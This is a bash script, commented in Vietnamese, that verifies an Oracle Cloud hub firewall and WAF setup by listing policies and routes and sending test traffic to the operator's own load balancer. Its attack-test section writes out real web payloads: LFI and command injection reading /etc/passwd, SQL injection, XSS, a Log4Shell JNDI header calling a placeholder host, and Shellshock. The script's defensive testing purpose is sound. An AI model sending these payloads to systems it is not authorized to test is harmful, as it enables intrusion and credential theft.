#!/usr/bin/env bash
# Kiểm chứng Hub A (2 OCI Network Firewall: DMZ + Internal) sau `20-orm-deploy.sh fw-on`.
# Chỉ đọc + gửi traffic thử (không tạo/sửa tài nguyên). Kết quả: scripts/out/verify-hub-fw.txt
#   ./42-verify-hub-fw.sh
set -uo pipefail
cd "$(dirname "$0")"
source ./lz.env
O=out/lz-core-outputs.json
oci_() { oci --profile "$OCI_CLI_PROFILE" --region "$REGION" "$@" 2>/dev/null; }
j() { jq -r "$1" "$O"; }
NET=$(j '.compartment_ids.network'); SPK=$(j '.compartment_ids["aims-prod-network"]')
LB=$(cd ../terraform/stacks/app-aims && terraform output -raw lb_public_ip)
REPORT=out/verify-hub-fw.txt; exec > >(tee "$REPORT") 2>&1
h() { printf '\n===== %s =====\n' "$1"; }
code() { curl -s -o /dev/null -m 10 -w '%{http_code}' "$@" || true; }

h "1. Output stack lz-core (hub_firewall)"
j '.hub_firewall | {enabled, routing_active, firewall_ips}'

h "2. Firewall + policy"
oci_ network-firewall network-firewall list --compartment-id "$NET" --all \
  --query 'data.items[].{name:"display-name",state:"lifecycle-state",ip:"ipv4-address"}' --output table
for P in $(j '.hub_firewall.policy_ids[]'); do
  echo "-- $(oci_ network-firewall network-firewall-policy get --network-firewall-policy-id "$P" --query 'data."display-name"' --raw-output):"
  # Thứ tự áp dụng = priority-order (chỉ có trong "list"); điều kiện chi tiết lấy bằng "get"
  for R in $(oci_ network-firewall security-rule list --network-firewall-policy-id "$P" --all \
             | jq -r '.data.items | sort_by(."priority-order") | .[] | "\(."priority-order")|\(.name)"'); do
    oci_ network-firewall security-rule get --network-firewall-policy-id "$P" --security-rule-name "${R#*|}" | jq -r --arg o "${R%%|*}" '.data
      | "  #\($o)\t\(.name)\t\(.action)\(if .action=="INSPECT" then "/"+.inspection else "" end)\tsrc=\((.condition."source-address" // [])|join(",")|if .=="" then "any" else . end)\tdst=\((.condition."destination-address" // [])|join(",")|if .=="" then "any" else . end)\tsvc=\((.condition.service // [])|join(",")|if .=="" then "any" else . end)"'
  done
done

h "3. Route table hub (ingress + subnet) — đích là private IP của firewall"
IPS=$(oci_ network private-ip list --subnet-id "$(oci_ network subnet list --compartment-id "$NET" --display-name sn-lzp-hub-fw-dmz --query 'data[0].id' --raw-output)" --all \
       --query 'data[].{id:id,ip:"ip-address"}'; \
      oci_ network private-ip list --subnet-id "$(oci_ network subnet list --compartment-id "$NET" --display-name sn-lzp-hub-fw-int --query 'data[0].id' --raw-output)" --all \
       --query 'data[].{id:id,ip:"ip-address"}')
NAMEMAP=$(echo "$IPS" | jq -s 'add | map({(.id): ("privateIp " + .ip)}) | add // {}')
oci_ network route-table list --compartment-id "$NET" --all | jq -r --argjson m "$NAMEMAP" '
  .data | sort_by(."display-name")[] | "-- \(."display-name")",
  (."route-rules"[] | "     \(.destination)  ->  \($m[."network-entity-id"] // (."network-entity-id" | split(".")[1]))")'

h "4. Spoke: không còn NAT riêng, default route -> DRG"
echo "NAT gateway trong cmp spoke: $(oci_ network nat-gateway list --compartment-id "$SPK" --all | jq -s '[(.[0].data // [])[] | select(."lifecycle-state"=="AVAILABLE")] | length')"
oci_ network route-table list --compartment-id "$SPK" --all | jq -r '.data[] | "-- \(."display-name")", (."route-rules"[] | "     \(.destination)  ->  \(."network-entity-id" | split(".")[1])")'
HUBNAT=$(oci_ network nat-gateway list --compartment-id "$NET" --all --query 'data[0]."nat-ip"' --raw-output)
echo "NAT IP của hub: $HUBNAT"

h "5. Inbound: Internet -> IGW -> FW-DMZ -> Public LB (WAF) -> FW-INT -> Private LB (OKE) -> pod"
echo "GET /                 : $(code "http://$LB/")"
echo "GET /api/health/      : $(code "http://$LB/api/health/")"
echo "HTTPS /api/health/    : $(code -k "https://$LB/api/health/")"
echo "-- Tấn công: 000 = FW-DMZ (IPS) reset kết nối; 403 = lọt IPS nhưng WAF chặn"
t() { printf '   %-30s %s\n' "$1" "$(code "${@:2}")"; }
t "Scanner UA sqlmap"         -A 'sqlmap/1.7.2#stable (https://sqlmap.org)' "http://$LB/"
t "Scanner UA nikto"          -A 'Mozilla/5.00 (Nikto/2.1.6)' "http://$LB/"
t "LFI ?file=/etc/passwd"     "http://$LB/?file=/etc/passwd"
t "RCE ?cmd=;cat /etc/passwd" "http://$LB/?cmd=%3Bcat%20%2Fetc%2Fpasswd"
t "SQLi UNION SELECT"         "http://$LB/?id=1%20UNION%20SELECT%20username,password%20FROM%20users"
t "SQLi ' OR '1'='1"          "http://$LB/api/products/?q=1%27%20OR%20%271%27=%271"
t "XSS <script>"              "http://$LB/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
t "Log4Shell header"          -H 'X-Api-Version: ${jndi:ldap://x.example.com/a}' "http://$LB/"
t "Shellshock UA"             -A '() { :; }; /bin/cat /etc/passwd' "http://$LB/"
echo "Sau tấn công, /api/health/: $(code "http://$LB/api/health/")"
echo "Port 22 tới LB (FW-DMZ chỉ cho 80/443, phải timeout): $(timeout 8 bash -c "</dev/tcp/$LB/22" 2>/dev/null && echo OPEN || echo 'timeout/closed')"

h "6. Bastion -> FW-INT -> Kubernetes API private (rule allow-bastion-k8s-api)"
export KUBECONFIG=out/kubeconfig-aims-prod PATH="$PATH:/snap/bin"
kubectl get nodes -o wide 2>&1 | sed 's/^/   /'
echo "   Pod AIMS Running: $(kubectl -n aims get pods --no-headers 2>/dev/null | grep -c Running) / $(kubectl -n aims get pods --no-headers 2>/dev/null | wc -l)"
echo "   Private LB (ingress-nginx): $(kubectl -n ingress-system get svc ingress-nginx-controller -o jsonpath='{.status.loadBalancer.ingress[0].ip}' 2>/dev/null)"

h "7. Từ worker node (Bastion -> FW-INT -> worker; worker -> FW-INT -> NAT hub): egress, chặn port lạ"
./41-bastion-ssh.sh "
  echo \"Egress IP (phải = NAT hub $HUBNAT): \$(curl -s -m 10 https://ifconfig.me)\"
  echo \"HTTPS ghcr.io (pull image): \$(curl -s -o /dev/null -m 10 -w '%{http_code}' https://ghcr.io/v2/)\"
  echo \"HTTP  example.com      : \$(curl -s -o /dev/null -m 10 -w '%{http_code}' http://example.com/)\"
  echo \"TCP 8080 portquiz.net (không thuộc service web -> deny-all-log): \$(curl -s -o /dev/null -m 8 -w '%{http_code}' http://portquiz.net:8080/ || true)\"
  echo \"TCP 22 github.com      : \$(timeout 8 bash -c '</dev/tcp/github.com/22' 2>/dev/null && echo OPEN || echo blocked/timeout)\"
  echo \"Spoke -> platform 10.157.1.10:22 (không có rule -> deny-all-log): \$(timeout 8 bash -c '</dev/tcp/10.157.1.10/22' 2>/dev/null && echo OPEN || echo blocked/timeout)\"
  echo \"Object Storage qua SGW : \$(curl -s -o /dev/null -m 10 -w '%{http_code}' https://objectstorage.$REGION.oraclecloud.com/) (404 = tới được)\"
  echo \"Container đang chạy    : \$(sudo crictl ps -q 2>/dev/null | wc -l)\"
" 2>&1 | grep -v -E '^>>|post-quantum|store now|pq.html'

h "8. Log firewall (90 phút gần nhất, gom theo action / rule / threat)"
# Bản ghi: logContent.type = com.oraclecloud.networkfirewall.{traffic,threat}; data.{action,rule,threatid,src,dst,dport}
# Kết nối bị chặn rơi vào rule deny-all-log (DROP tường minh cuối policy) => có trong traffic log.
LG=$(j '.security.log_group_id')
LGC=$(oci_ logging log-group get --log-group-id "$LG" --query 'data."compartment-id"' --raw-output)
sleep 60   # log ingest trễ 1-2 phút (lần đầu sau khi bật log có thể ~5 phút)
for N in threatlog-nfw-lzp-hub-dmz trafficlog-nfw-lzp-hub-dmz threatlog-nfw-lzp-hub-int trafficlog-nfw-lzp-hub-int; do
  L=$(oci_ logging log list --log-group-id "$LG" --display-name "$N" --query 'data[0].id' --raw-output)
  R=$(oci_ logging-search search-logs --search-query "search \"$LGC/$LG/$L\"" --limit 1000 \
       --time-start "$(date -u -d '-90 min' +%FT%TZ)" --time-end "$(date -u +%FT%TZ)")
  echo "-- $N: $(echo "$R" | jq '.data.results | length') bản ghi"
  echo "$R" | jq -r '[.data.results[].data.logContent.data
      | "\(.action)\t\(.rule)\t\(.threatid // ("tcp/" + .dport + " -> " + .dst))"]
      | group_by(.) | map("   \(length)\t\(.[0])") | .[]' | sort -rn | head -10
done
echo; echo ">> Đã lưu $REPORT"
